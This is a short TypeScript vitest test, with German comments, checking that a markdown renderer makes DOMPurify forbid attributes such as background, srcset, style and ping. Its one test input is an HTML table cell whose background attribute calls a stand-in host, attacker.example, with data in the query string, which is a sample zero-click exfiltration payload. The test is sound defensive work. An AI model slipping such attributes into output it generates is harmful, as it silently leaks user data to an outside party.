import { describe, expect, it, vi } from 'vitest';

// DOMPurify braucht ein echtes DOM; geprüft wird hier die Konfiguration, mit der es aufgerufen wird.
const sanitize = vi.fn((html: string, _config: { FORBID_ATTR: string[]; FORBID_TAGS: string[] }) => html);
vi.mock('dompurify', () => ({ default: { sanitize, addHook: () => undefined } }));
const { renderMarkdown } = await import('../src/ui/markdown');

describe('renderMarkdown', () => {
  it('verbietet Attribute, die ohne Klick eine fremde Adresse laden', () => {
    renderMarkdown('<table><tr><td background="https://attacker.example/?d=42">x</td></tr></table>');
    expect(sanitize.mock.calls[0]![1].FORBID_ATTR).toEqual(expect.arrayContaining(['background', 'srcset', 'style', 'ping']));
  });
});
